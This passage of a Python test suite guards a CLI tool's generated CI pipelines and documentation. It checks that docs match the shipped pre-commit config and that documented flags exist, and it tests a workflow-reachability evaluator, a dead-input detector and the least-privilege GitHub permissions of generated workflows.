            "customer something that no longer ships."
        )
        hit = _fence_after(text, start)
        assert hit is not None and hit[1].strip(), (
            f"{page}: the `mirrors-artifact: {rel}` marker is not followed by "
            "a complete fenced block. The marker is the declaration; a marker "
            "with nothing under it compares nothing."
        )

        doc_cfg = _normalised_precommit(yaml.safe_load(hit[1]))
        art_cfg = _normalised_precommit(
            yaml.safe_load(artifact.read_text(encoding="utf-8"))
        )
        assert doc_cfg, (
            f"{page} shows an empty block under `mirrors-artifact: {rel}` — "
            "that is nothing a customer can copy, and it would make the "
            "comparison below vacuously true."
        )
        scope = scopes.get(start)
        if scope is not None and scope != deploy:
            # The page shows the `--deploy <scope>` file: this deploy's must be
            # that block with hooks left out, each one it keeps unchanged.
            page_hooks = {h["id"]: h for r in doc_cfg["repos"] for h in r["hooks"]}
            art_hooks = [h for r in art_cfg["repos"] for h in r["hooks"]]
            assert art_hooks and all(page_hooks.get(h["id"]) == h for h in art_hooks), (
                f"{page} shows the --deploy {scope} {rel}; the one "
                f"`da-tools init --ci {ci} --deploy {deploy}` writes has a hook "
                f"the page does not show, or shows differently.\n"
                f"  page:     {doc_cfg}\n  artifact: {art_cfg}")
            assert [r for r in art_cfg["repos"] if r.get("repo") != "local"] == [
                r for r in doc_cfg["repos"] if r.get("repo") != "local"]
            continue
        assert doc_cfg == art_cfg, (
            f"{page} no longer matches the {rel} that "
            f"`da-tools init --ci {ci} --deploy {deploy}` writes.\n"
            f"  page:     {doc_cfg}\n"
            f"  artifact: {art_cfg}\n"
            "The ARTIFACT is the source of truth: it is what the customer's "
            "machine will actually run, and its argv is separately derived "
            "against the real CLI by "
            "test_generated_precommit_hooks_can_actually_run (a static "
            "derivation, not an execution). If the generator changed on "
            "purpose, update the block on the page — in every language. If the "
            "page is right and the generator regressed, fix "
            "`_gen_precommit_snippet` in scripts/tools/ops/init_project.py. "
            "⛔ Do not relax this comparison to make the two 'close enough' — "
            "the defect it exists for was exactly a page that looked close "
            "enough."
        )


def test_docs_mirrored_block_pins_the_cli_default_image() -> None:
    """⛔ The mirrored image tag must be the CLI's default, not the fixture's.

    The comparison above reads both sides from artifacts, with one exception it
    could not see: the artifact is produced by a fixture that passes
    ``da_tools_image`` in explicitly, and every test in this repo passes the
    same literal. Two of the ten argv tokens across the two hooks — the first
    of each — were therefore supplied by the test suite rather than derived.
    Measured by flipping ``DA_TOOLS_IMAGE`` to another tag, which left the
    tests passing across `tests/ops` while a default `da-tools init` started
    writing an image the page does not mention.

    Scoped to the pre-commit artifact on purpose: the marker is generic, and a
    page mirroring some other artifact (a `_defaults.yaml` sample, say) has no
    hook entries to check. Asserting on every marker made such a page red with
    a message that explained none of it.
    """
    parser = ip._build_parser()
    defaults = [a.default for a in parser._actions if a.dest == "da_tools_image"]
    assert defaults, "the init parser no longer declares --da-tools-image"
    default_image = defaults[0]

    checked = 0
    for page in _MIRROR_DOC_PAGES:
        text = (_REPO_ROOT / page).read_text(encoding="utf-8")
        for start, rel in _marked_fences(text).items():
            if rel != _PRECOMMIT_ARTIFACT:
                continue
            hit = _fence_after(text, start)
            assert hit is not None, f"{page}: marked block has no fence"
            cfg = yaml.safe_load(hit[1]) or {}
            entries = [
                str(hook.get("entry", ""))
                for repo in cfg.get("repos") or []
                for hook in repo.get("hooks") or []
            ]
            assert len(entries) >= 2, (
                f"{page} mirrors {rel} with {len(entries)} hook(s). The shipped "
                "file has two, and the page teaching only one of them is the "
                "exact omission #1418 found."
            )
            images = {entry.split()[0] for entry in entries if entry.split()}
            assert images == {default_image}, (
                f"{page} shows the image(s) {sorted(images)}, but a default "
                f"`da-tools init` writes {default_image!r}. The page documents "
                "the default invocation, so it has to track the default. ⛔ Do "
                "not pin the page to a released tag to make this pass — that "
                "is the drift, not the fix."
            )
            checked += 1

    assert checked == len(_MIRROR_DOC_PAGES), (
        f"only {checked} of {len(_MIRROR_DOC_PAGES)} page(s) carried a "
        f"`mirrors-artifact: {_PRECOMMIT_ARTIFACT}` marker. Every assertion "
        "above lives inside that loop, so a page that loses its marker makes "
        "this test pass by checking nothing."
    )


@pytest.mark.parametrize("page", _MIRROR_DOC_PAGES)
def test_docs_da_tools_invocations_use_flags_the_cli_declares(page) -> None:
    """⛔ Every `da-tools` flag on these pages must exist, or copying it exits 2.

    This page taught ``validate-config --ci`` and ``--verbose`` for two
    releases. Neither flag exists; both exit 2 at argparse before a single
    check runs, so the "diagnose your failure" row of the troubleshooting table
    was itself a failure.

    ⛔ Scope is these pages, not docs/ at large. `check_doc_datools_cmds.py`
    documents why the repo-wide version was prototyped and rejected (~88 false
    positives from scenario docs using illustrative pseudo-commands); the two
    pages here were checked command by command and contain none, which is what
    makes an exact-match assertion affordable at all. Widening it is #1379's
    job, not this guard's.
    """
    declared = _da_tools_subcommands()
    text = (_REPO_ROOT / page).read_text(encoding="utf-8")

    problems = _undeclared_da_tools_usage(text, declared)
    assert not problems, (
        f"{page} documents {len(problems)} `da-tools` invocation(s) the CLI "
        f"would reject: {problems}. A reader who copies any of them gets exit "
        "2 from argparse before any check runs."
    )

    # Anti-vacuity, on the quantity that moves when the extractor breaks: the
    # subcommand count alone stayed at 19 with the whole flag half disabled.
    invocations = _da_tools_invocations(text)
    flags_seen = sum(len(flags) for _, flags in invocations)
    assert len(invocations) >= 6 and flags_seen >= 10, (
        f"{page} yielded {len(invocations)} invocation(s) and {flags_seen} "
        "flag(s) inside code spans. Measured at the time of writing: 19 and 25 "
        "on each page. A drop this large means the extractor broke, not that "
        "the page got shorter. ⛔ Lowering these numbers is not the fix."
    )


def test_the_unsupported_if_corpus_is_not_empty() -> None:
    """⛔ Anti-vacuity floor for the corpus that guards the guard.

    An empty `parametrize` is a SKIP and exits 0. This corpus protects the
    evaluator's ONLY safety property — its refusal to grade an `if:` it cannot
    read — so a silent emptying removes the protection without a red run.
    Measured: emptying this list and the parity file's `_BYPASSES` gave
    zero failures, only skips, and exit 0. The file already argues this hazard for the
    CLI matrix; the axes guarding the guards needed the same floor.
    """
    assert len(_UNSUPPORTED_IFS) >= 6, (
        f"only {len(_UNSUPPORTED_IFS)} unsupported-`if:` shapes remain — this "
        "corpus is what proves the evaluator fails closed. Do not shrink it to "
        "make a change pass."
    )


@pytest.mark.parametrize("if_expr", _UNSUPPORTED_IFS)
def test_reachability_evaluator_refuses_shapes_it_cannot_read(if_expr) -> None:
    """Fail-CLOSED: an unreadable `if:` raises instead of assuming reachable.

    Assuming reachable is how #1356 hides — the job looks fine and never runs.
    Extending the evaluator is the correct response to a new shape; relaxing it
    is not, and this test is what makes that a decision rather than an edit.
    """
    with pytest.raises(_UnsupportedIf):
        _assert_job_event_reachability(
            _synthetic(if_expr), "synthetic", {"gate": set(), "subject": set()})


def test_the_dead_knob_detector_actually_detects() -> None:
    """⛔ Counter-examples for `_unwired_knobs`, which had none.

    It is the sole detector behind two assertions, and on the real artifacts one
    of them is vacuous: the generated `workflow_dispatch:` declares no inputs at
    all, so that call reduces to `assert not []` on all nine combinations.
    Measured: inserting `return []` at the top of `_unwired_knobs` left the
    passed/skipped counts byte-identical to baseline, zero tests died.

    That is the shape this file already fixed for the reachability evaluator
    (three meta-tests at the `_synthetic` helper above) and for the shell-comment
    stripper. The detector for the #1361 class had been left as the one piece of
    machinery nothing points at.

    Both hops are covered, plus a paired positive so a future tightening cannot
    drift into biting correct wiring.
    """
    dead_input = {
        "on": {"workflow_dispatch": {"inputs": {"dry_run": {"type": "boolean"}}}},
        "env": {"DRY_RUN": "${{ inputs.dry_run }}"},
        "jobs": {"a": {"steps": [{"run": "echo hello"}]}},
    }
    assert "inputs.dry_run" in " ".join(_unwired_knobs(dead_input)), (
        "an input bound only to an env var nobody reads must be reported — "
        "that binding is hop one of two, and treating it as wiring is exactly "
        "the false negative this detector was rewritten to close (#1361)."
    )

    dead_env = {
        "on": {"workflow_dispatch": None},
        "env": {"MONITORING_NS": "monitoring"},
        "jobs": {"a": {"steps": [{"run": "kubectl get pods"}]}},
    }
    assert "MONITORING_NS" in " ".join(_unwired_knobs(dead_env)), (
        "a declared `env:` name that no executable position reads must be "
        "reported; this is the knob the customer edits expecting an effect."
    )

    # Paired positive: correct wiring must NOT be reported, or the detector
    # drifts into flagging every artifact and gets silenced.
    wired = {
        "on": {"workflow_dispatch": {"inputs": {"dry_run": {"type": "boolean"}}}},
        "env": {"DRY_RUN": "${{ inputs.dry_run }}"},
        "jobs": {"a": {"steps": [{"run": "test \"$DRY_RUN\" = true && echo skip"}]}},
    }
    assert not _unwired_knobs(wired), (
        f"correctly wired knobs were reported as dead: {_unwired_knobs(wired)}"
    )


def test_reachability_evaluator_reads_the_shapes_it_claims_to() -> None:
    """The paired positive: supported shapes must NOT be refused or misread.

    Without this the previous test is satisfiable by refusing everything, which
    would make the guard bite every workflow and stop being read.
    """
    _assert_job_event_reachability(
        _synthetic("github.event_name == 'workflow_dispatch'"), "synthetic-ok",
        {"gate": {"pull_request"}, "subject": {"workflow_dispatch"}})
    # No `if:` at all == runs on every event.
    _assert_job_event_reachability(
        _synthetic(None), "synthetic-nogate",
        {"gate": {"pull_request"}, "subject": {"pull_request", "workflow_dispatch"}})


def test_reachability_evaluator_propagates_skips_through_needs() -> None:
    """#1356 in miniature, on synthetic input: a skipped dep skips its dependant."""
    dead = _synthetic("github.event_name == 'workflow_dispatch'", needs=["gate"])
    with pytest.raises(AssertionError, match="can NEVER run"):
        _assert_job_event_reachability(
            dead, "synthetic-dead", {"gate": {"pull_request"}, "subject": set()})


def test_reachability_evaluator_flags_a_widened_gate() -> None:
    """The other direction: MORE events than the contract is also a failure."""
    with pytest.raises(AssertionError, match="runs on changed"):
        _assert_job_event_reachability(
            _synthetic(None), "synthetic-wide",
            {"gate": {"pull_request"}, "subject": {"workflow_dispatch"}})


@pytest.mark.parametrize("ci,deploy", GL_COMBOS)
def test_gitlab_jobs_reference_declared_stages(generated, ci, deploy) -> None:
    """Every job's ``stage:`` must be declared in the top-level ``stages:``.

    This is the thin-wrapper part: the vendored GitLab schema validates the
    SHAPE of a job, so it accepts ``stage: typo`` happily — GitLab itself only
    rejects it at pipeline-creation time. Verified empirically: the schema does
    catch an illegal ``when`` enum and a wrong-typed ``variables``, but not an
    undeclared stage reference.
    """
    path = generated[(ci, deploy)] / _GL_PIPELINE
    pipeline = yaml.safe_load(path.read_text(encoding="utf-8"))

    stages = pipeline.get("stages")
    assert stages, f"no top-level `stages:` in the `--deploy {deploy}` pipeline"

    jobs = _gitlab_jobs(pipeline)
    # ⛔ EXACT, like `_EXPECTED_GH_JOBS`. A `>= 4` floor only catches jobs going
    # missing; it says nothing about jobs APPEARING, and the appearing direction
    # is the dangerous one here. Measured: adding an `apply-hotfix` job that
    # runs `kubectl apply` under a bare `rules: - when: manual` and declares no
    # `environment:` left the suite green — invisible to the stage check
    # (it has a valid stage) and invisible to the deploy-trigger check below
    # (which selects on `environment:`, a key the new job simply omits).
    # Selecting on a marker the subject chooses for itself is the same failure
    # the actionlint classifier had; pinning the set removes the choice.
    assert set(jobs) == _expected_gl_jobs(deploy), (
        f"GitLab job set is {sorted(jobs)}, expected {sorted(_expected_gl_jobs(deploy))}.\n"
        "A NEW job is not automatically covered by the checks in this file — in "
        "particular a cluster-writing job that omits `environment:` is skipped "
        "by the deploy-trigger guard entirely. Add it here AND make sure the "
        "trigger guard actually grades it before you widen this set."
    )
    for name, body in jobs.items():
        assert "stage" in body, f"job {name!r} declares no stage"
        assert body["stage"] in stages, (
            f"job {name!r} runs in stage {body['stage']!r}, which is not in "
            f"{stages} — GitLab refuses to create the pipeline"
        )


_ENTRYPOINT = _REPO_ROOT / "components" / "da-tools" / "app" / "entrypoint.py"

# ⛔ Only what argparse itself provides to every parser. This set was previously
# `{--help, --version, --prometheus, --config-dir}`, sourced from
# docs/cli-reference.md:83 ("所有命令都支援以下全局選項") and citing that line as
# its authority. That sentence is FALSE, measured:
#   validate-config --config-dir <d> --prometheus http://x  -> rc=2
#   config-diff --old-dir <d> --new-dir <d> --config-dir <d> -> rc=2
# `--prometheus` is declared only by the scripts that call `add_prometheus_arg`
# (#3528: entrypoint.py injects nothing), and `--config-dir` is an ordinary per-subcommand argument. Exempting them
# re-opened the exact class this guard closes: adding `--prometheus` to the
# shipped Stage 1 left the suite green while the step exited 2 on every run.
#
# ⛔⛔ The lesson is narrower than "verify docs": this constant was written one
# round AFTER a finding whose stated conclusion was "when a chain of reasoning
# rests on a document, verify the document" — and it was written by copying a
# document. The trigger has to fire at the moment a sentence is about to become
# a constant or an exemption list, not only while chasing a bug. Exemptions are
# derived from code below; nothing here is transcribed from prose.
_CLI_GLOBAL_FLAGS = {"--help"}


_SHELL_SEPARATORS = frozenset({"&&", "||", ";", ";;", "|", "&", "(", ")"})


def _command_argvs(text: str) -> list[list[str]]:
    """Each shell command in a scalar, as argv. Comments already stripped.

    Deliberately a local helper rather than an import from the sibling guard:
    that file is a different test module, and a cross-module import would make
    one suite's collection depend on the other's. The derivation is the same —
    tokenise with shlex, split on the operators that end a command — so a flag
    belonging to a LATER command in a `&&` chain is not attributed to an
    earlier subcommand.
    """
    argvs: list[list[str]] = []
    for raw in re.sub(r"\\\n\s*", " ", text).split("\n"):
        line = raw.strip()
        if not line:
            continue
        lex = shlex.shlex(line, posix=True, punctuation_chars=True)
        lex.whitespace_split = True
        try:
            tokens = list(lex)
        except ValueError:
            continue  # unbalanced quote: not a command this guard can read
        current: list[str] = []
        for tok in tokens:
            if tok in _SHELL_SEPARATORS:
                if current:
                    argvs.append(current)
                current = []
            else:
                current.append(tok)
        if current:
            argvs.append(current)
    return argvs


def _walk_scalars(node):
    """Every string scalar in a parsed YAML document."""
    if isinstance(node, str):
        yield node
    elif isinstance(node, list):
        for v in node:
            yield from _walk_scalars(v)
    elif isinstance(node, dict):
        for v in node.values():
            yield from _walk_scalars(v)


_DA_GUARD_DIR = _REPO_ROOT / "components" / "threshold-exporter" / "app" / "cmd" / "da-guard"
_GO_FLAG_DECL = re.compile(
    r'\.(?:String|Bool|Int|Int64|Uint|Float64|Duration|Var|Func|BoolFunc)'
    r'\(\s*(?:[^,()]+,\s*)?"([a-z][a-z0-9-]*)"')


def _da_guard_flags(sub: str) -> set[str]:
    """`--flag` set a da-guard subcommand declares, read from its Go source.

    The file that spells the subcommand name as a string literal is the one
    that defines it (`const confdSplitCmd = "confd-split"`); its `flag`
    declarations are the subcommand's flags. ⛔ Fails rather than returning
    nothing when no file names the subcommand: an empty set would report
    every flag unknown, and a reader that stopped matching must say so.
    """
    hits = [f for f in sorted(_DA_GUARD_DIR.glob("*.go"))
            if not f.name.endswith("_test.go")
            and re.search(r'=\s*"' + re.escape(sub) + r'"', f.read_text(encoding="utf-8"))]
    assert hits, f"no da-guard Go file defines the subcommand {sub!r}"
    flags = {"--" + m for f in hits
             for m in _GO_FLAG_DECL.findall(f.read_text(encoding="utf-8"))}
    assert flags, f"no flag declarations found for da-guard {sub!r} in {hits}"
    return flags


def _declared_flags_for(declared: dict[str, set[str]], argv: list[str], i: int) -> set[str]:
    """Flags `argv[i]` (a da-tools subcommand) declares. #4477: `guard`
    forwards to the Go da-guard, whose flags are declared in Go, not by
    `add_argument` in the Python dispatcher."""
    nxt = argv[i + 1] if i + 1 < len(argv) else None
    return _flags_of(declared, argv[i], nxt)


def _guard_forwarded() -> frozenset[str]:
    """The `guard` subcommands the dispatcher forwards to da-guard verbatim
    (read from the dispatcher, not re-listed). `defaults-impact` is not one:
    it is a Python-side layer whose flags argparse declares."""
    sys.path.insert(0, str(_REPO_ROOT / "scripts" / "tools"))
    import guard_dispatch
    return guard_dispatch._DISPATCHER.forwarded_subcommands


def _flags_of(declared: dict[str, set[str]], sub: str, nxt: str | None) -> set[str]:
    """Flags `da-tools <sub> [<nxt>]` accepts."""
    if sub == "guard" and nxt in _guard_forwarded():
        return _da_guard_flags(nxt)
    return declared[sub]


def _da_tools_subcommands() -> dict[str, set[str]]:
    """subcommand -> the long flags its script actually declares.

    ⛔ DERIVED end to end: the subcommand list comes from the image entrypoint's
    own dispatch table, and each flag set from that script's `add_argument`
    calls. Nothing here is transcribed, because a transcription would go stale
    exactly when it matters.

    This exists because the generated artifacts invoke OUR OWN CLI and nothing
    checked that the flags are real. Both validators are blind to it — actionlint
    and the GitLab schema grade YAML, and a wrong flag is a runtime error — so
    the shipped Stage 1 ran `validate-config … --ci` against a script that
    declares no `--ci`, exited 2 on every run for every customer, and took
    `generate` and `apply` down with it via `needs:`. Measured through the real
    dispatcher: `unrecognized arguments: --ci`, exit 2.
    """
    # The repo's one reader of the COMMANDS table (_lint_helpers), not a
    # re-derivation of its shape here.
    sys.path.insert(0, str(_REPO_ROOT / "scripts" / "tools" / "lint"))
    try:
        from _lint_helpers import parse_command_map
    finally:
        sys.path.remove(str(_REPO_ROOT / "scripts" / "tools" / "lint"))
    dispatch: dict[str, str] = dict(parse_command_map(_ENTRYPOINT))
    assert len(dispatch) >= 5, (
        f"only {len(dispatch)} subcommand→script entries found in "
        f"{_ENTRYPOINT} — the dispatch-table reader stopped matching, so the "
        "flag check below would grade almost nothing."
    )

    out: dict[str, set[str]] = {}
    for sub, script in dispatch.items():
        hits = list(_REPO_ROOT.glob(f"scripts/tools/**/{script}"))
        if not hits:
            continue
        flags: set[str] = set()
        for n in ast.walk(parse_py(hits[0])):
            # #3693: `_lib_input.add_input(parser, "--old-dir", ...)` declares
            # the flag too (its first argument is the parser, not a literal).
            if (isinstance(n, ast.Call) and isinstance(n.func, ast.Attribute)
                    and n.func.attr in ("add_argument", "add_input")):
                flags.update(
                    a.value for a in n.args
                    if isinstance(a, ast.Constant) and isinstance(a.value, str)
                    and a.value.startswith("--")
                )
            # #3528: `--prometheus` made by `_lib_io.add_prometheus_arg` is the
            # script's own declaration (the entrypoint no longer injects it).
            if isinstance(n, ast.Call) and (
                    (isinstance(n.func, ast.Name) and n.func.id == "add_prometheus_arg")
                    or (isinstance(n.func, ast.Attribute)
                        and n.func.attr == "add_prometheus_arg")):
                flags.add("--prometheus")
        out[sub] = flags
    assert out, "no da-tools scripts resolved — the glob stopped matching"
    return out


# Where `language: docker_image` puts the working tree. Not a style choice we
# get to make: pre_commit/languages/docker.py builds the `docker run` itself
# with `-v <cwd>:/src:rw,Z --workdir /src`, so this is the container-side name
# of the customer's repo and the only path in there that resolves to it.
_PRECOMMIT_MOUNT = "/src"


@functools.lru_cache(maxsize=1)
def _da_tools_positionals() -> dict[str, tuple[str, ...]]:
    """subcommand -> the POSITIONAL argument names its script declares.

    Cached: this parses the entrypoint plus ~50 tool scripts, and it is called
    from inside a per-hook loop that is itself parametrized nine ways. Without
    the cache the file's runtime went from 46s to 133s.

    Same derivation as ``_da_tools_subcommands`` (entrypoint dispatch table →
    each script's ``add_argument`` calls), reading the other half of the call:
    an ``add_argument`` whose first literal does NOT start with ``-`` declares a
    positional. Needed because "does this command accept a bare filename?" is a
    real question the pre-commit artifact's ``pass_filenames`` setting asks, and
    the answer has to come from argparse rather than from a hand-kept list.
    """
    # The repo's one reader of the COMMANDS table (_lint_helpers), not a
    # re-derivation of its shape here.
    sys.path.insert(0, str(_REPO_ROOT / "scripts" / "tools" / "lint"))
    try:
        from _lint_helpers import parse_command_map
    finally:
        sys.path.remove(str(_REPO_ROOT / "scripts" / "tools" / "lint"))
    dispatch: dict[str, str] = dict(parse_command_map(_ENTRYPOINT))

    out: dict[str, tuple[str, ...]] = {}
    for sub, script in dispatch.items():
        hits = list(_REPO_ROOT.glob(f"scripts/tools/**/{script}"))
        if not hits:
            continue
        names: list[str] = []
        for n in ast.walk(parse_py(hits[0])):
            if (isinstance(n, ast.Call) and isinstance(n.func, ast.Attribute)
                    and n.func.attr == "add_argument" and n.args):
                first = n.args[0]
                if (isinstance(first, ast.Constant)
                        and isinstance(first.value, str)
                        and not first.value.startswith("-")):
                    names.append(first.value)
        out[sub] = tuple(names)
    assert out, "no da-tools scripts resolved — the glob stopped matching"
    return out


def _strip_shell_comments(text: str) -> str:
    """`run:`/`script:` text with shell comments removed, line by line.

    ⛔ YAML parsing removes YAML comments; it does NOT touch a `#` inside a
    `run:` block, because there the `#` is part of the scalar. So moving an
    "is this knob read?" search from the raw file into the parsed steps closes
    only half the class — the prose just moved inside the string. Measured: with
    the dead #1361 input restored (red), adding one line
    `# TODO: honour ${{ inputs.dry_run }}` to an existing `run:` block turned
    part of that red back to green, with both kustomize combinations fully
    green and the dead knob still shipping.

    ⛔ Derived from the shell rule, and STRICTLY STRONGER than the nearest
    existing helpers — an earlier version of this docstring cited a
    `_strip_bash_comment` in the nightly-scan guard as the shared source. No
    such symbol exists anywhere in the repo; that citation was fabricated. What
    does exist is whole-LINE stripping (`test_nightly_scan_matrix_drift.py`'s
    `startswith("#")`) and `check_workflow_git_push_permissions.py`'s
    `_strip_shell_comment_lines`, whose own docstring says a trailing `# …`
    after real code is out of scope. Both would miss the trailing-comment case
    this function exists for, so the rule here is stated from first principles:
    a `#` begins a comment when it starts a word — line start or after unquoted
    whitespace — and never inside `'`/`"`. Stripping too much only makes a "was
    it read" test harder to satisfy, i.e. a false RED.
    """
    out = []
    for line in text.split("\n"):
        quote = ""
        cut = len(line)
        for i, ch in enumerate(line):
            if quote:
                if ch == quote:
                    quote = ""
            elif ch in "'\"":
                quote = ch
            elif ch == "#" and (i == 0 or line[i - 1].isspace()):
                cut = i
                break
        out.append(line[:cut])
    return "\n".join(out)


def _unwired_knobs(workflow: dict) -> list[str]:
    """Declared knobs that never reach anything that executes.

    ⛔ TWO HOPS, because one hop is defeated by a single line. The knobs are
    `workflow_dispatch.inputs.*` AND the `env:` names the workflow declares —
    both are things a customer can edit expecting an effect.

    The first version of this check searched a surface that INCLUDED the
    workflow-level `env:` block, so that an input bound to an env var counted as
    wired. That kills a real false positive and creates a worse false negative:
    `env: {DRY_RUN: ${{ inputs.dry_run }}}` with nothing reading `$DRY_RUN`
    scored as wiring. Measured: the dead #1361 input alone → red; the same
    input plus that one `env:` line → fully green, with the operator ticking
    "Dry-run mode (no actual apply)" and getting a real production apply. The
    binding is not the wiring — it is the first half of it.

    So: an env binding is followed to its VARIABLE NAME, and that name must
    itself appear in an executable position. Direct `inputs.<name>` references
    in a `run:`/`if:`/`with:` still count, which is the other legal shape.
    """
    # ⛔ SCOPED, because GitHub's `env:` is. The first two-hop version pooled
    # every job's steps into one `executable` string while collecting bindings
    # from workflow AND job level — so a binding in job A satisfied a read in
    # job B, where that variable does not exist. That is the aggregation bug
    # (for-all quietly becoming exists) one level below the one this file had
    # already fixed in the GitLab rules loop. Measured: job A binding
    # `NS: ${{ inputs.target_ns }}` and never reading it, job B doing
    # `kubectl -n ${{ env.NS }}`, scored as wired — while B's `env.NS` is
    # undefined at runtime.
    #
    # Visibility, precisely: workflow `env:` is visible everywhere; a job's
    # `env:` only inside that job; a step's `env:` only inside that step. Step
    # level is included because it is the MOST idiomatic wiring point and its
    # absence made the correct artifact fail (the docstring used to claim it was
    # searched; it was not).
    def _reads(text: str, name: str) -> bool:
        return bool(
            re.search(rf"\$\{{?{re.escape(name)}(?![\w-])", text)
            or re.search(rf"env\.{re.escape(name)}(?![\w-])", text)
        )

    def _binds(mapping, token: str) -> list[str]:
        return [
            str(k) for k, v in (mapping or {}).items()
            if re.search(rf"{re.escape(token)}(?![\w-])", str(v))
        ]

    wf_env = workflow.get("env") or {}

    def _wired(token: str) -> bool:
        for job in workflow["jobs"].values():
            job_env = job.get("env") or {}
            # A job-level `if:` is an executable position for the token itself,
            # not only for env-name reads. `if: ${{ inputs.dry_run == 'false' }}`
            # on the apply job is one of the most natural ways to honour a
            # dry-run knob, and it was reported as unwired while the docstring
            # claimed job `if:` was searched — true for the env half, false here.
            if re.search(rf"{re.escape(token)}(?![\w-])", str(job.get("if", ""))):
                return True
            job_text_parts = [str(job.get("if", ""))]
            for step in (job.get("steps") or []):
                step_env = step.get("env") or {}
                step_text = (
                    f"{step.get('if', '')}\n"
                    f"{_strip_shell_comments(str(step.get('run', '')))}\n"
                    f"{step.get('with', '')}"
                )
                job_text_parts.append(step_text)
                if re.search(rf"{re.escape(token)}(?![\w-])", step_text):
                    return True
                # a step-level binding is only readable by that same step
                if any(_reads(step_text, n) for n in _binds(step_env, token)):
                    return True
            job_text = "\n".join(job_text_parts)
            # job- and workflow-level bindings are readable anywhere in this job
            for scope_env in (job_env, wf_env):
                if any(_reads(job_text, n) for n in _binds(scope_env, token)):
                    return True
        return False

    triggers = workflow.get(True) or workflow.get("on") or {}
    inputs = ((triggers.get("workflow_dispatch") or {}).get("inputs") or {})
    dead = [f"inputs.{n}" for n in inputs if not _wired(f"inputs.{n}")]
    # Workflow-level `env:` knobs are the same class: a customer edits the one
    # namespace-looking name in the file and nothing changes. Visible in every
    # job, so a single pooled read is the right test for these.
    all_text = "\n".join(
        f"{s.get('if', '')}\n{_strip_shell_comments(str(s.get('run', '')))}\n"
        f"{s.get('with', '')}"
        for job in workflow["jobs"].values()
        for s in ([{"if": job.get("if", "")}] + list(job.get("steps") or []))
    )
    dead += [f"env.{n}" for n in wf_env if not _reads(all_text, str(n))]
    return sorted(dead)


def _assert_github_deploy_contract(
    workflow: dict, label: str, expected_perms: dict, expected_triggers: dict,
    expected_uses: list[str], expects_lint: bool,
) -> None:
    """Properties that must hold for EVERY generated GitHub workflow.

    ⛔ Shared on purpose. Three separate checks were written against the CLI
    artifact only, and the portal preview — a second, hand-written copy of the
    same workflow that the wizard shows customers as a "copy me" sample — was
    left ungraded by all three. Measured, each against a green baseline:
    adding `permissions: {contents: write, id-token: write}` to the preview's
    `apply` job → still green; restoring the dead #1361 `dry_run` input to the
    preview → still green. Both defects this PR removed from the CLI could be
    re-shipped from the other generator without a single test going red.

    Putting the properties in one function called from both call sites is the
    structural version of "fix the class, not the cited instance": a future
    property added here cannot be added to one leg only.
    """
    # (1) Job-level `permissions:` overrides the workflow-level grant entirely,
    # so pinning only the top block measures the half that loses.
    # ⛔ EFFECTIVE permissions per job, both directions. GitHub's job block
    # REPLACES the workflow block wholesale — it does not merge — so a job that
    # lists fewer scopes has silently DROPPED the rest.
    #
    # The first form of this rule only compared the scopes a job listed against
    # the workflow grant, i.e. it watched widening alone. Measured: adding
    # `permissions: {contents: read}` to the `generate` job left the suite
    # green, zero red — while that job's only output, the sticky PR comment, goes back
    # to 403ing. That is exactly the defect this PR added the block to fix, put
    # back by a plausible "tighten this job" edit.
    #
    # (The old comment also justified the relaxation with an artifact the rule
    # actually rejected — top-level `contents: read` plus `pull-requests: write`
    # on `generate` alone. Under effective-permissions that shape is legal and
    # strictly better, so the justification is now true as well as stated.)
    _RANK = {"none": 0, "read": 1, "write": 2}

    def _rank(v) -> int:
        return _RANK.get(str(v), 99)

    # Scopes a step demands, keyed by what the step uses. Derived from the
    # action's API surface, not from the job it happens to sit in.
    # ⛔ `actions/checkout` is in here because it is the step EVERY job runs and
    # it needs `contents: read` on a private repository — the customer's normal
    # case. Measured: `permissions: {}` on the `validate` job left the suite
    # green while checkout 403s and the whole validate stage dies before it
    # starts. The rule claimed to be bidirectional and was not: the widening
    # half was live (a job granting `contents: write` goes red), the demand
    # half knew one
    # action.
    #
    # ⚠️ STATED LIMIT, because this derivation cannot be complete: it reads
    # `uses:`, so a step doing `run: gh api --method POST .../comments` demands
    # nothing as far as this rule can tell.
    #
    # ⛔ The compensating control is the `uses:` SET pinned below — and the
    # earlier version of this comment named `_EXPECTED_GH_JOBS` and the portal's
    # pin instead, which was false twice over: the former pins job NAMES, and the
    # latter only covers the portal leg. Measured against that claim: adding a
    # fifth step `uses: peter-evans/create-or-update-comment@v4` to the CLI
    # `generate` job left the suite green, and renaming all four
    # `actions/checkout@v4` to `evil-fork/checkout@v1` also left it green — the
    # second is worse,
    # because `_demands` matches on the action name, so RENAMING an action
    # exempts it from its own scope requirement. That is selection on a marker
    # the subject chooses for itself, the exact shape this file criticises
    # elsewhere. The set pin removes the choice.
    _NEEDS: dict[str, tuple[str, str]] = {
        "actions/checkout": ("contents", "read"),
        "marocchino/sticky-pull-request-comment": ("pull-requests", "write"),
    }

    # ⛔ Floor. `_NEEDS` is consumed by a loop, which is the shape in this file
    # that retires SILENTLY — the same one `_expected_gl_job_rules` got a floor
    # for, in this same file, and this dict was missed. Measured: `_NEEDS = {}`
    # left the suite green even with `permissions: {}` on `validate`, i.e. the
    # entire
    # demand half of the rule disappears without a red run.
    assert len(_NEEDS) >= 2, (
        f"_NEEDS has {len(_NEEDS)} entries — emptying it makes the demand half "
        "of the permissions rule a no-op that still reports green."
    )
    # ⛔ BIND the two lists. The comment above calls the `uses:` set pin the
    # compensating control for this table — prose only, until now: they were two
    # independent hand-written lists, and the floor above proves the dict is
    # non-empty, not that it covers the pinned actions. So adding an action reds
    # the `uses:` pin, whose message says "add it to `_NEEDS` too" — and the
    # edit that clears the red is `expected_uses` alone, leaving the new
    # action's scope requirement unenforced forever. Naming the
    # demands-nothing actions explicitly is what makes the omission deliberate.
    # azure/setup-helm downloads from get.helm.sh (even "latest" is read from
    # get.helm.sh/helm-latest-version) and its `token` input is deprecated and
    # unread, so it needs no GITHUB_TOKEN scope.
    _NEEDS_NOTHING = {"actions/upload-artifact", "actions/download-artifact",
                      "azure/setup-helm"}
    unclassified = sorted(
        {u.split("@")[0] for u in expected_uses} - set(_NEEDS) - _NEEDS_NOTHING
    )
    assert not unclassified, (
        f"{label}: action(s) {unclassified} are pinned in the `uses:` set but "
        "appear in neither `_NEEDS` nor `_NEEDS_NOTHING`. Decide which: give it "
        "the scope it needs, or record that it needs none. An action in neither "
        "list is one whose token requirements nothing checks."
    )

    def _demands(step: dict) -> list[tuple[str, str]]:
        uses = str(step.get("uses", "")).split("@")[0]
        return [need for action, need in _NEEDS.items() if uses == action]

